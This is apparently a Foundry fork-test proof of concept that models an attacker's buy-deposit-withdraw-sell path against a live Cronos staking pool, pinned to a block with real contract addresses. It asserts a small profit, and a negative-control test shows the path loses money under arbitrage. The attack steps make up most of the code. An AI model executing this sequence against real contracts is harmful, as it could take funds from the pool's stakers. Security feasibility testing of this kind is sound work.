// SPDX-License-Identifier: MIT
pragma solidity 0.8.20;

import "forge-std/Test.sol";

interface IERC20F {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
}
interface IRouterF {
    function swapExactTokensForTokens(uint256, uint256, address[] calldata, address, uint256)
        external
        returns (uint256[] memory);
}
interface ISCF {
    function deposit(uint256) external;
    function withdraw(uint256) external;
    function getPendingReward(address) external view returns (uint256);
    function userInfo(address) external view returns (uint256, uint256);
    function bonusEndBlock() external view returns (uint256);
    function rewardPerBlock() external view returns (uint256);
    function totalStaked() external view returns (uint256);
}
interface IV3F {
    struct P {
        address tokenIn;
        address tokenOut;
        uint24 fee;
        address recipient;
        uint256 deadline;
        uint256 amountIn;
        uint256 amountOutMinimum;
        uint160 sqrtPriceLimitX96;
    }
    function exactInputSingle(P calldata p) external payable returns (uint256);
}
interface IV2PairF {
    function getReserves() external view returns (uint112, uint112, uint32);
}

contract EX54ForkTest is Test {
    uint256 constant PIN = 113361692;
    address constant ATK = address(0xA11CE);
    address constant ARB = address(0xB0B);
    address constant POOL = 0xc3c0E4CD5aA51090bd73cC07E6ecC48Aca6d8c68;
    address constant SINGLE = 0x0804702a4E749d39A35FDe73d1DF0B1f1D6b8347;
    address constant USDC_B = 0xc21223249CA28397B4B6541dfFaEcC539BfF0c59;
    address constant USDC_N = 0x3D7F2C478aAfdB65542BCB44bCeeC05849999d2D;
    address constant ROUTER = 0x145863Eb42Cf62847A6Ca784e6416C1682b1b2Ae;
    address constant V3ROUTER = 0x88d6757C6303f94B11Bfd23087383e871B938780;
    address constant PAIR = 0x0fBAB8A90CAC61b481530AAd3a64fE17B322C25d;

    function setUp() public {
        vm.createSelectFork("https://cronos.drpc.org", PIN);
    }

    function swapV3(address who, address tin, address tout, uint256 amt) internal returns (uint256) {
        vm.startPrank(who, who);
        IERC20F(tin).approve(V3ROUTER, type(uint256).max);
        uint256 out = IV3F(V3ROUTER).exactInputSingle(
            IV3F.P({
                tokenIn: tin,
                tokenOut: tout,
                fee: 100,
                recipient: who,
                deadline: block.timestamp,
                amountIn: amt,
                amountOutMinimum: 0,
                sqrtPriceLimitX96: 0
            })
        );
        vm.stopPrank();
        return out;
    }

    function test_LiveState() public {
        assertEq(IERC20F(SINGLE).balanceOf(POOL), 25817185389679556822926061);
        assertEq(ISCF(POOL).totalStaked(), 25817185389679556822926061);
        assertEq(ISCF(POOL).bonusEndBlock(), 118192000);
        assertEq(ISCF(POOL).rewardPerBlock(), 239463000000000000);
        (uint112 r0, uint112 r1,) = IV2PairF(PAIR).getReserves();
        assertEq(uint256(r0), 101610290508716345008850500);
        assertEq(uint256(r1), 2183464049);
    }

    function test_FullPath490() public {
        deal(USDC_N, ATK, 490e6, false);
        uint256 bridged = swapV3(ATK, USDC_N, USDC_B, 490e6);
        vm.startPrank(ATK, ATK);
        IERC20F(USDC_B).approve(ROUTER, type(uint256).max);
        address[] memory pb = new address[](2);
        pb[0] = USDC_B;
        pb[1] = SINGLE;
        uint256[] memory bs = IRouterF(ROUTER).swapExactTokensForTokens(bridged, 0, pb, ATK, block.timestamp);
        uint256 bought = bs[1];
        IERC20F(SINGLE).approve(POOL, type(uint256).max);
        ISCF(POOL).deposit(bought);
        uint256 end = ISCF(POOL).bonusEndBlock();
        vm.roll(end);
        vm.warp(block.timestamp + 2_115_000);
        uint256 pending = ISCF(POOL).getPendingReward(ATK);
        ISCF(POOL).withdraw(bought);
        uint256 sa = IERC20F(SINGLE).balanceOf(ATK);
        IERC20F(SINGLE).approve(ROUTER, type(uint256).max);
        address[] memory ps = new address[](2);
        ps[0] = SINGLE;
        ps[1] = USDC_B;
        IRouterF(ROUTER).swapExactTokensForTokens(sa, 0, ps, ATK, block.timestamp);
        uint256 bo = IERC20F(USDC_B).balanceOf(ATK);
        vm.stopPrank();
        uint256 finalNative = swapV3(ATK, USDC_B, USDC_N, bo);
        emit log_named_uint("bought", bought);
        emit log_named_uint("pending", pending);
        emit log_named_uint("final_native", finalNative);
        emit log_named_int("profit", int256(finalNative) - int256(490e6));
        assertEq(finalNative, 497835211);
    }

    function test_EarlyWithdrawLocked() public {
        deal(SINGLE, ATK, 1000e18, false);
        vm.startPrank(ATK, ATK);
        IERC20F(SINGLE).approve(POOL, type(uint256).max);
        ISCF(POOL).deposit(1000e18);
        (bool a,) = POOL.call(abi.encodeWithSignature("withdraw(uint256)", uint256(1000e18)));
        (bool b,) = POOL.call(abi.encodeWithSignature("withdrawAll()"));
        (bool c,) = POOL.call(abi.encodeWithSignature("emergencyWithdraw()"));
        vm.stopPrank();
        assertFalse(a, "withdraw before end must revert not yet");
        assertFalse(b, "withdrawAll before end must revert not yet");
        assertFalse(c, "emergencyWithdraw before end must revert not yet");
    }

    function test_NegArbRestoresPrice() public {
        // Independent negative control: an external SINGLE holder arbitrages the pool back to
        // the pre-trade price after our buy. Attacker is then forced to sell into fair-price reserves.
        deal(USDC_N, ATK, 500e6, false);
        uint256 bridged = swapV3(ATK, USDC_N, USDC_B, 500e6);
        vm.startPrank(ATK, ATK);
        IERC20F(USDC_B).approve(ROUTER, type(uint256).max);
        address[] memory pb = new address[](2);
        pb[0] = USDC_B;
        pb[1] = SINGLE;
        IRouterF(ROUTER).swapExactTokensForTokens(bridged, 0, pb, ATK, block.timestamp);
        uint256 bought = IERC20F(SINGLE).balanceOf(ATK);
        IERC20F(SINGLE).approve(POOL, type(uint256).max);
        ISCF(POOL).deposit(bought);
        vm.stopPrank();

        (uint112 r0, uint112 r1,) = IV2PairF(PAIR).getReserves();
        uint256 A = _solveArb(uint256(r0), uint256(r1), 101610290508716345008850500, 2183464049);
        deal(SINGLE, ARB, A, false);
        vm.startPrank(ARB, ARB);
        IERC20F(SINGLE).approve(ROUTER, type(uint256).max);
        address[] memory ps = new address[](2);
        ps[0] = SINGLE;
        ps[1] = USDC_B;
        IRouterF(ROUTER).swapExactTokensForTokens(A, 0, ps, ARB, block.timestamp);
        vm.stopPrank();

        uint256 end = ISCF(POOL).bonusEndBlock();
        vm.roll(end);
        vm.warp(block.timestamp + 2_115_000);
        vm.startPrank(ATK, ATK);
        ISCF(POOL).withdraw(bought);
        uint256 sa = IERC20F(SINGLE).balanceOf(ATK);
        IERC20F(SINGLE).approve(ROUTER, type(uint256).max);
        address[] memory ps2 = new address[](2);
        ps2[0] = SINGLE;
        ps2[1] = USDC_B;
        IRouterF(ROUTER).swapExactTokensForTokens(sa, 0, ps2, ATK, block.timestamp);
        uint256 bo = IERC20F(USDC_B).balanceOf(ATK);
        vm.stopPrank();
        uint256 finalNative = swapV3(ATK, USDC_B, USDC_N, bo);
        emit log_named_int("profit_after_arb", int256(finalNative) - int256(500e6));
        assertLt(finalNative, 360e6, "arb must produce large loss");
    }

    function _solveArb(uint256 r0, uint256 r1, uint256 S0, uint256 U0) internal pure returns (uint256) {
        uint256 lo = 0;
        uint256 hi = 50_000_000e18;
        for (uint256 i; i < 80; i++) {
            uint256 mid = (lo + hi) / 2;
            uint256 aeff = mid * 997 / 1000;
            uint256 out = r1 * aeff / (r0 + aeff);
            uint256 S2 = r0 + mid;
            uint256 U2 = r1 - out;
            if (U2 * S0 <= U0 * S2) hi = mid;
            else lo = mid + 1;
        }
        return hi;
    }
}
